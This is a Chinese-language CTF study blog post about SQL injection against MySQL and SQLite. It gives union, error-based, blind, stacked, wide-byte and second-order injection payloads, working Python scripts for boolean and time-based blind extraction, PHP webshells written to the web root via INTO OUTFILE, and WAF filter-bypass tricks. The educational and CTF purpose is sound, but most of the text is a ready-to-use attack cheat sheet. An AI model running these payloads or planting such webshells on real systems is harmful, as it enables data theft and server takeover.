---
title: SQL注入
date: 2026-12-03 22:27:17
updated: 2026-12-03 22:27:17
categories:
  - [ web ]
tags:
  - web
draft: false
catalog: true
description: sql注入大致总结
cover: "https://img.yuexianxian.top/blog%5C/152237932_p0_master1200.jpg"
---
基础知识
- `user()`：当前数据库用户
- `database()`：当前数据库名
- `version()`：当前使用的数据库版本
- `@@datadir`：数据库存储数据路径
- `concat()`：联合数据，用于联合两条数据结果。如 `concat(username,0x3a,password)`，但是他是只能在单行内拼接
- `group_concat()`：和 `concat()` 类似，如 `group_concat(DISTINCT+user,0x3a,password)`，用于把多条数据==一次注入==出来
 是 MySQL 的聚合函数，把多行结果合并成一个字符串，默认用逗号分隔。例如表有 `users`、`articles`、`admins`，结果就是 `users,articles,admins`
- `concat_ws()`：用法类似
- `hex()` 和 `unhex()`：用于 hex 编码解码
- `ASCII()`：返回字符的 ASCII 码值
- `CHAR()`：把整数转换为对应的字符
- `load_file()`：以文本方式读取文件，在 Windows 中，路径设置为 `\\`
- `select xxoo into outfile '路径'`：权限较高时可直接写文件

## 基础注入类型

**构造闭合**
SQL 处理语句后台的写法：
```plain
SELECT username,password FROM users WHERE id = ?
```
这里的问号可以有多种的闭合方式, `$id`, `'$id'`, `"$id"`, `($id)`
目的：为了判断后台执行指令的结构
假设输入的$id=1‘ | '1 | "1 | 1"以此判断
### 数字型注入
 1.首先通过`Order by` 确定列数，方便后续注入
 2.- 使用联合查询 `union` 基于 `information_schema` 拿到数据库名\
 a.  1 union SELECT 1,schema_name  FROM information_schema.schemata;
```plain
SELECT后面的1仅仅只是占位符，本身没有实际意义，只是为了凑列数，而schema_name就是真正想读的数据 
information_schema 是 MySQL/MariaDB 的系统元数据库
schemata是其中的一张表，专门存放当前数据库实例中所有数据库的名字
schema_name是schemata表里的一列，每一行就是一个数据库名
```
 b.  1 union SELECT schema_name,2 FROM information_schema.schemata;
```plain
schema_name 一定要放在会显示的列名上面 比如password不显示 但是username显示 那么就用第二种。
```
一般步骤我们都是先获取当前库 ( `database()` ) 的表，再去看其他库的。
这里我们基于 `UNION` `GROUP_CONCAT(table_name)` 和 `information_schema.tables`
所以构造：
```plain
1 union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()
```

之后便是去获得列的对应字段名也就是列名了
这里我们使用 `UNION` `GROUP_CONCAT(column_name)` 和 `information_schema.columns`
故构造\
1 union select 1,group_concat(column_name) from information_schema.columns where table_schema=database()

然后直接读取里面的数据就行了哦

### 字符型注入
 假设一个登录系统，那么他会接收两个参数 用户名和密码 后台的查询语句可能这样写
```plain
SELECT * FROM users WHERE username=$username AND password=$password;
```
 开发时，预期数据收到的参数都为字符，使用字符进行查询的数据库的注入漏洞 我们称为字符型注入。
 先构造单引号的闭合
 这里我们让 `$username= -1' or '1'='1' --`(也就是万能密码)
 构造结果便如下：
```plain
 SELECT * FROM users WHERE username='-1' or '1'='1' -- ' AND password='$password';
```
 
 `Where` 的条件永真 , 直接输出 `SELECT * FROM users` 的所有内容
下面的步骤和数字型注入其实差不多

### 盲注
 盲注是指攻击者不能直接获取数据库中的信息，需要通过一些技巧来判断或推断出数据库中的数据。盲注主要分为布尔盲注和时间盲注两种。
 
 规定用户的查询没有回显，所以仅靠上文所说的方式我们无法获得数据，所以我们选用盲注\
`$sql = "SELECT username,password FROM users WHERE id = ".$_GET["id"];`

#### 1.布尔盲注
 使用 length(）获取长度信息(看条件是否满足)
 id = 1 AND length(username)= NUM
 
 `SUBSTR()` 函数用于截取字符串中的一部分。利用 `SUBSTR()` 函数，逐步截取数据库中的某个数据：
`SUBSTR(string, start, length)` 其中，`string` 表示要截取的字符串，`start` 表示截取的起始位置，`length` 表示截取的长度。`SUBSTR()` 函数会从字符串的 `start` 位置开始，截取指定长度的字符。（过程很繁琐，我们一般是编写脚本）

除了上述用法 `SUBSTR()` 函数还可以用于替换字符串中的某个字符
`UPDATE users SET username=SUBSTR(username,1,3)||'***'||SUBSTR(username,7) WHERE username='admin'`（||是连接运算符，有时候过滤 or 的时候可以代替使用）
上面的 SQL 语句的作用是将管理员账户的用户名中的第 4 到第 6 个字符替换为`***`
故通过对该函数的组合使用，可以在不使用联合注入和依赖可视回显的方式拿到对应数据：
```plain
ELECT username,password FROM users WHERE id = 1 AND SUBSTR((SELECT password FROM users WHERE username='admin'),1,1)='a'
稍微解释一下这个代码的意思：
SUBSTR((SELECT password FROM users WHERE username='admin'),1,1)='a'这里是通过substr取出password里面的第一个字符，然后和'a'进行比较，如果第一个字符是a的话，页面就正常返回，如果不是a的话，页面就不是正常返回
```
其他可利用函数：
```plain
MID() 函数也是用于截取字符串的函数：
MID(string, start, length)
MID("Hello, World!", 1, 5) # 返回的结果为"Hello"
SUBSTR("Hello, World!", 1, 5) # 返回的结果为"Hello"
```

```plain
CONCAT()：一起显示
CONCAT(string1, string2, ...)
SELECT username,password FROM users WHERE id = 1 union select CONCAT(username,'-',password),1 from users
```
我们使用的脚本：
```plain
import requests
import time
url = "http://docker.qingcen.net:43697/" 
result = ""
for i in range(1, 100):
    low = 32
    high = 127
    
    while low < high:
        mid = (low + high) // 2
        
        # 1. 爆库名
        payload = f"' OR ascii(substr((SELECT database()),{i},1))>{mid}#"
        # 2. 爆表名
        # payload = f"' OR ascii(substr((SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()),{i},1))>{mid}#"
        # 3. 爆列名
        # payload = f"' OR ascii(substr((SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='flag'),{i},1))>{mid}#"
        # 4. 爆数据(这里面需要写入表名与列名)
        # payload = f"' OR ascii(substr((SELECT group_concat(id,name,passwd,secret) FROM flag),{i},1))>{mid}#"
        
        params = {"username": payload, "password": "1"}
        
        try:
            res = requests.get(url, params=params)
            if "Login successful." in res.text:
                low = mid + 1
            else:
                high = mid
        except:
            time.sleep(1)
            continue
            
    if low <= 32:
        break
        
    result += chr(low)
    print(chr(low), end="", flush=True)
```

#### 2.时间盲注
其实和布尔差不多，只不过是利用 SQL 语句的执行时间来判断 SQL 语句的真假，从而逐步推断出数据库中的数据。
- `IF()`
`IF()` 函数是一种条件判断函数，它用于判断指定条件是否成立，并根据判断结果返回不同的值
```plain
IF(condition, value_if_true, value_if_false)
	SLEEP()
```
`SLEEP()` 函数是时间盲注的核心，其语法为 `SLEEP(seconds)`

通常 `IF` 和 `SLEEP` 两函数会一起使用
`SELECT * FROM users WHERE username='admin' AND IF(SLEEP(5),1,0)`
使用实例：
- 利用延时函数，如 `SLEEP()` 函数或者 `BENCHMARK()` 函数，来判断是否注入成功。
```plain
	SELECT username,password FROM users WHERE id = 1 AND IF(ASCII(SUBSTR(username,1,1))=97,SLEEP(5),0)
```
- 利用时间戳
可以利用数据库中的时间戳函数，如`UNIX_TIMESTAMP()` 函数来构造延时语句，如：
`SELECT username,password FROM users WHERE id = 1 AND IF(UNIX_TIMESTAMP()>1620264296,SLEEP(5),0)`
- 利用函数返回值
可以利用函数的返回值，如 `LENGTH()` 函数、`SUBSTR()` 函数等，来判断是否注入成功
```plain
SELECT username,password FROM users WHERE id = 1 AND IF(LENGTH(username)=4,SLEEP(5),0)
```
- `BENCHMARK()`
`BENCHMARK()` 函数是一种用于重复执行指定语句的函数，在 MySQL 等数据库中支持使用。`BENCHMARK()` 函数的语法通常如下：
BENCHMARK(count,expr)`count` 表示要重复执行的次数，`expr` 表示要重复执行的语句
时间盲注脚本
```plain
import requests
import time
url = "http://docker.qingcen.net:43704/" 
result = ""
for i in range(1, 100):
    low = 32
    high = 127
    
    while low < high:
        mid = (low + high) // 2
        
        # 1. 爆库名
        payload = f"' OR IF(ascii(substr((SELECT database()),{i},1))>{mid}, sleep(3), 0)#"
        # 2. 爆表名
        # payload = f"' OR IF(ascii(substr((SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()),{i},1))>{mid}, sleep(3), 0)#"
        # 3. 爆列名
        # payload = f"' OR IF(ascii(substr((SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='flag'),{i},1))>{mid}, sleep(3), 0)#"
        # 4. 爆数据
        # payload = f"' OR IF(ascii(substr((SELECT group_concat(flag) FROM flag),{i},1))>{mid}, sleep(3), 0)#"
        
        params = {"id": payload}
        
        try:
            res = requests.get(url, params=params, timeout=5)
            if res.elapsed.total_seconds() > 2.5:
                low = mid + 1
            else:
                high = mid
        except requests.exceptions.Timeout:
            low = mid + 1
        except:
            time.sleep(1)
            continue
            
    if low <= 32:
        break
        
    result += chr(low)
    print(chr(low), end="", flush=True)
```

### 报错注入
顾名思义，通过报错信息获取数据的方法
- `updatexml()`:\
`updatexml()` 是 MySQL 中的一种 XML 处理函数，它用于更新 XML 格式的数 据，其标准的用法如下：
`UPDATEXML(xml_target, xpath_expr, new_value)`
其中，`xml_target` 是要更新的 XML 数据，`xpath_expr` 是要更新的节点路 径，`new_value` 是新的节点值,但是这个函数有一个缺陷，如果第二个参数包含特殊符号时会报错，并且会把第二个参数的内容显示在报错信息中，同时 xpath_expr 必须是单行单列的字符串

通过这个特性，我们用 `concat()` 函数 将查询语句和特殊符号拼接 在一起，就可以将查询结果显示在报错信息中
`SELECT username, password FROM users WHERE id = 1 and updatexml(1, concat(0x7e,version()), 3)`

不过要注意的是 `updatexml()` 的报错长度存在字符长度限制，目前有两 种方法来解决这个问题：
- `LIMIT()`\
`SELECT username, password FROM users WHERE id = 1 and updatexml(1,concat(0x7e, (select username from users limit 1,1)),3);`
(limit1,1 表示跳过第 1 行，取下面的一行，行是从 0 开始计数的，第 0 行即 user 那些 column 名)
- substr()\
Substr()和 substring()函数实现的功能是一样的，均为截取字符串。SUBSTR(string, start, length)
```plain
AND updatexml(1,concat(0x7e,(select substr(flag,1,16) from flag),0x7e),1)#
```
我们来一个例题吧
这是 qingctf 的 ezsql_12
我们打开题目，继续先判断闭合类型，发现是`'`
![](https://img.yuexianxian.top/blog%5C/54598717-467b-44f5-b145-5e11a971e597.png)
发现他没有给我们任何 1 回显，我们初步可以判断是报错回显，用 payload：
```plain
' AND updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=database()),0x7e),1) #a
```
![](https://img.yuexianxian.top/blog%5C/b4131181-f871-47a0-8b9b-860ccfa13e89.png)
然后看列名
```plain
' AND updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_schema=database()),0x7e),1) #a
```
![](https://img.yuexianxian.top/blog%5C/992e8c68-58b1-4ba4-80bb-2c7cea62e519.png)
然后直接查询就行
```plain
' AND updatexml(1,concat(0x7e,(select group_concat(flag) from flag),0x7e),1) #a
```
![](https://img.yuexianxian.top/blog%5C/ce8c6274-7d08-49a2-8d0e-ce12b8694cf9.png)
然后用 substr()来看
```plain
' AND updatexml(1,concat(0x7e,(select substr(group_concat(flag),15,30) from flag),0x7e),1) #a
```
这样我们就可以得到我们的 flag 了！！！
### 堆叠注入
这个必须开启多语句\
在碰到一些 wdf 把我们的关键词全部禁止了之后，我们可以尝试一下堆叠注入，其核心即是通过 prepare 来预处理命令，进而再通过 execute 来执行的过程(在这个过程中，我们一定要用分号来分隔)\
concat('sele','ct ')这个函数可以将括号里面的合并，我们通过这个函数可以绕过任意的字母限制\
set 可以设置变量，方便我们后续的预处理\
prepare st1 from @s1   对@s1 这个我们设置的变量进行预处理\
execute st1   直接执行预处理之后的命令\
update <表名> set <列名>=‘……’\
注意：堆叠注入之后我们是看不到回显的，因此我们一般找到该数据库中默认查询的表，然后将我们的命令通过该表来进行回显
```plain
1';set @s1=concat('updat','e employees set name=(sel','ect group_concat(table_name) from information_schema.tables where table_schema=database())');
prepare st1 from @s1;execute st1#
```
这就是一个十分经典的堆叠注入+二次外带\
之后里面的命令和我们一般的 sql 注入差不多


我们来一个例题(qingchen 的 EZSQL_11)：
打开题目，输入‘，发现错误，即可不能表明是单引号闭合
![](https://img.yuexianxian.top/blog%5C/a63db2fe-4b86-4e67-9675-1f7470ec09b4.png)

发现 sql 注入，我们尝试一下基础语句，很简单就可以确定列数为 4，但是在尝试的过程中我们发现他过滤了我们的 select，那么我们该如何绕过呢？
想到堆叠注入，我们可以通过之前这个系列前面几题的经验，猜到这个默认表名叫啥，然后二次代入查看回显(注意在堆叠注入里面我们不需要使用列占位)
```plain
';set @s1=concat('update employees set name=(sel','ect group_concat(table_name) from information_schema.tables where table_schema=database())');prepare str1 from @s1 ;execute str1 #1
```
![](https://img.yuexianxian.top/blog%5C/14bbacfb-9c62-44de-96f5-18a44f14fd87.png)
通过二次回显看到表名，然后我们继续接下来操作
```plain
';set @s1=concat('update employees set name=(sel','ect group_concat(column_name) from information_schema.columns where table_schema=database())');prepare str1 from @s1 ;execute str1 #1
```
![](https://img.yuexianxian.top/blog%5C/ed7565ca-4806-4e69-a58d-e4162d9880ef.png)
然后直接查询就行
```plain
';set @s1=concat('update employees set name=(sel','ect group_concat(flag) from flag)');prepare str1 from @s1 ;execute str1 #1
```
就可以获得 flag 了

### 宽字节注入
我们引入一个字符数大小为两个字节的为宽字节，比如 GBK 编码，我们汉字通常使用的就是 GBK 编码，也就是说一次性会读取两个字节。\
有一些函数会将我们传入的‘转义为/’，从未使我们的 SQL 语句失效，在这种情况下就不容易完成注入，所以出现了宽字节注入，通过宽字节绕过转义字符\
拿%df 来说，比如我们上传%df‘，这时，我们经过相应的函数就会被转义为%df/’，但是/的 url 编码是%5c，此时我们得到的就是%df%5c%27，由于我上文所说的 GBK 为两字节，所以我们%df%5c 会被当成一个去变为汉字，后面刚好还加了一个'，达到了我们的目的--SQL 注入(要使用 hackbar 发送)(要使用-- 而非#a，因为#会被截断从而丢弃)
```plain
%df'or 1=1--或者%df'or 1=1%23
```
### 木马暴力破解
当我们在网页上的用户权限足够高时，我们可以尝试使用直接注入木马病毒来直接获得 flag
```plain
' union select "<?php @eval($_POST[1]);?>" into outfile '/var/www/html/1.php'#
```
注意：这个是 MYSQL 特有的，还有需要注意列数

如果被过滤了就换个写法：
```plain
' union select 1,1,'<?php system($_GET[0]);?>'
into dumpfile '/var/www/html/shell_43275.php'#a
```
### 二次注入
二次注入是指已存储 （数据库、文件）的用户输入被读取后再次进入到 SQL 查询语句中导致的注入。\
二次注入是 sql 注入的一种，但是比普通 sql 注入利用更加困难，利用门槛更高。普通注入数据直接进入到 SQL 查询中，而二次注入则是输入数据经处理后存储，取出后，再次进入到 SQL 查询。\
原理：二次注入的原理，在第一次进行数据库插入数据的时候，仅仅只是使用了 addslashes 或者是借助 get_magic_quotes_gpc 对其中的特殊字符进行了转义，在写入数据库的时候还是保留了原来的数据，但是数据本身没变\
我们直接上例题：
![](https://img.yuexianxian.top/blog%5C/f53e5309-8142-4f85-8107-48ae67281069.png)
我们可以看到这里有登入页面还有注册页面，由此我们几乎可以推断这就是一个二次注入，那么我们先注册吧
![](https://img.yuexianxian.top/blog%5C/899b3f15-c9aa-4cae-a631-ad07a73ef99a.png)
注册成功，我们直接登入，发现可以直接登入进去，然后就可以找到 flag
## 不同的数据库
我上文所述的基础注入类型都是在 mysql 中完成的，那么显然，肯定不会只有那一个数据库，接下来我们将介绍不同的数据库性质及一些注入方法
### SQLite
一种嵌入式数据库
特点：
SQLite 不支持 `#` 的注释，需要用 `--` （`--` 后面不需要跟空格），语法和 mysql 差不多，在这个数据库中，通常不需要、也没法像 MySQL 那样直接爆出库名，所以我们一般是直接来爆表名
基础常用 payload：
```plain
#查询字段数
-1' union select 1,2,3;
1' order by 3;
#查版本
0' union select 1,2,sqlite_version();
#查询表名和列名 通过查询 sqlite_master 表来实现：
-1' union select 1,2,(select sql from sqlite_master limit 0,1),4;

-1' union select 1,2,(select group_concat(sql,'<br>') from sqlite_master where type='table'),4;

#当存在多个表时，我们可以用 limit 关键字逐行读取，也可以使用 group_concat 关键字进行聚合：
-1' union select 1,2,(select group_concat(sql) from sqlite_master),4;
0' union select 1,2,tbl_name FROM sqlite_master  limit 2 offset 1 --
#查询数据
-1' union select 1,2,(select group_concat(username,password) from table_name),4;

布尔盲注
#根据查询正确或错误时的页面回显来判断数据内容： 
-1' or length(sqlite_version())=5/*
-1' or length(sqlite_version())=6/*

-1' or substr((select group_concat(sql) from sqlite_master),1,1)>'a'/*
-1' or substr((select group_concat(sql) from sqlite_master),1,1)<'a'/*
-1' or substr((select group_concat(sql) from sqlite_master),2,1)>'b'/*
-1' or substr((select group_concat(sql) from sqlite_master),2,1)<'b'/*
-1' or substr((select group_concat(sql) from sqlite_master),3,1)>'C'/*
-1' or substr((select group_concat(sql) from sqlite_master),3,1)<'C'/*
......

时间盲注
#QLite 没有 sleep() 函数，但是有个 randomblob(N) 函数，其作用是返回一个 N 字节长的包含伪随机字节的 BLOG。 N 是正整数。可以用它来制造延时。
并且 SQLite 没有 if，所以我们需要使用 case...when 来构造查询语句：
-1' or (case when(substr(sqlite_version(),1,1)='3') then randomblob(1000000000) else 0 end)/*

```
注意：在 SQLite 中，`group_concat()` 函数最多只能接受 1 个或 2 个参数：
1. 第一个参数：需要被拼接的字段或字符串
2. 第二个参数（可选）：自定义的分隔符（默认是逗号）
## 过滤绕过方法
### 绕过空格
1.内联注释替代：
直接用内联注释 `/**/` 替代空格，但是注意不能替代 `--` 中的空格。  
Username：`'UNION/**/SELECT/**/1,group_concat(id,name,passwd,secret),3,4/**/FROM/**/flag#`Password：`随意`\
2.括号包裹替代：
利用函数或子查询自带的括号隔离关键字。  
Username：`'UNION(SELECT(1),group_concat(id,name,passwd,secret),(3),(4)FROM(flag))#`Password：`随意`
3.URL 编码字符替代：
`%09` (Tab)、`%0b` (垂直制表符)、`%0c` (换页)、`%0a` (换行)。  
这些都可以用来替代空格，但注意不要用 `%0a` 来替代 `--` 中的空格，因为 `--` 是行注释，使用 `%0a` 换行符会导致后面的数据根本没有被注释。  
Username：`'UNION%0cSELECT%0c1,group_concat(id,name,passwd,secret),3,4%0cFROM%0cflag--%0c`Password：`随意`  
这种 URL 编码的记得用 bp 或者 hackbar 发送，不要用网页输入框
### 绕过 wdf 对于特定字母的过滤
a. # 被过滤 等被过滤，我们换成引号闭合后面的就行了，不注释，改平衡（where ‘1’ or ‘）\
b.or 可以用||代替\
c.过滤字母，重叠双写绕过\
d.注释拆分与替换（MySQL 常用）:
普通注释拆分：`se/**/lect`（数据库会忽略 `/**/` 里的内容）
内联注释绕过：`/*!select*/` 或 `/*!50000select*/`（这是 MySQL 特有的语法，WAF 往往不识别，但数据库能正常解析执行）\
f.编码绕过:url编码以及十六进制编码\
g.堆叠注入

### 过滤逗号
在逗号被禁了之后我们一般会用 **JOIN 派生表** 替代逗号
具体的语法：
```plain
union select 1,2,3     --这是正常写法
```
```plain
union select * from
(select 1)a join (select 2)b join (select 3)c   --这是使用join派生表的写法
```

具体的话我们来一个例题吧(qingcen 中的 ezsql_20)
打开题目，我们很容易的知道这是单引号闭合，然后我们尝试一下万能密码
![](https://img.yuexianxian.top/blog%5C/4472d444-1242-4686-a6c1-7527db21283b.png)
sql 注入成功，我们尝试获取数据库中的数据，结果发现我们好像被拦截了，经过尝试后发现拦截的是逗号，我们使用 join 派生表来尝试绕过
```plain
' union select * from
(select group_concat(schema_name) FROM information_schema.schemata)a join (select 2)b join (select 3)c  #a
```
![](https://img.yuexianxian.top/blog%5C/3e09432a-2620-4501-bbdb-5ef20983b0cf.png)
注入成功，我们接下来就是正常流程
```plain
' union select * from
(select group_concat(table_name) FROM information_schema.tables where table_schema=database())a join (select 2)b join (select 3)c  #a
```
![](https://img.yuexianxian.top/blog%5C/e8a990b6-2170-4ad7-b4d0-dd4fc1cca6b3.png)


```plain
' union select * from
(select group_concat(column_name) FROM information_schema.columns where table_schema=database())a join (select 2)b join (select 3)c  #a
```
![](https://img.yuexianxian.top/blog%5C/12f58abd-d3f8-42dc-83e8-c1dca3e3bded.png)

最终 payload：
```plain
' union select * from
(select group_concat(secret) FROM flag)a join (select 2)b join (select 3)c  #a
```
得到 flag
## 基础做题过程总结
1.判断是否有 SQL 注入：\
直接判断：`'` `"`  `1`\
布尔判断：`' or true #a`  `" or true #a`  `1 or true #a` \
(`1' and 1=1 #a` 和`1' and 1=2 #a`) (`1" and 1=1 #a`和`1" and 1=2 #a`)\
时间盲注判断：`' or sleep(3) #a`   (结构同上)\
(如果都不行的话，先看看过滤)\
2.注入语句:(以数字类型来举例,列数自己判断)：\
a. `1 union SELECT 1,group_concat(schema_name)  FROM information_schema.schemata #a`数据库\
b. `1 union select 1,group_concat(table_name) from information_schema.tables where table_schema=database() #a`表\
c.`1 union select 1,group_concat(column_name) from information_schema.columns where table_schema=database() #a`或者`1 union select 1,group_concat(column_name) from information_schema.columns where table_name='名字' #a`列\
d.`1 union select 1,<secret> from <flag> #a`获取 flag
